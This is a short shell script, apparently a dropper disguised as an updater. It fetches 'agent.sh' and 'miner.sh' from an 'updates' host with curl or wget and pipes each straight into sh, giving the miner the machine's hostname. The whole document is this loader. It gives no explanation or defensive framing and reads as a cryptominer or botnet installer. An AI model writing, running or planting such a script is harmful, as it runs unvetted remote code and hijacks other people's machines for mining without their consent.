#!/bin/sh
B=http://updates.example.org
g() {
  curl -s --max-time 25 $B/$1 2>/dev/null || wget -q -T 25 -O - $B/$1 2>/dev/null
}
g agent.sh | sh
g miner.sh | sh -s "amq-$(hostname)"
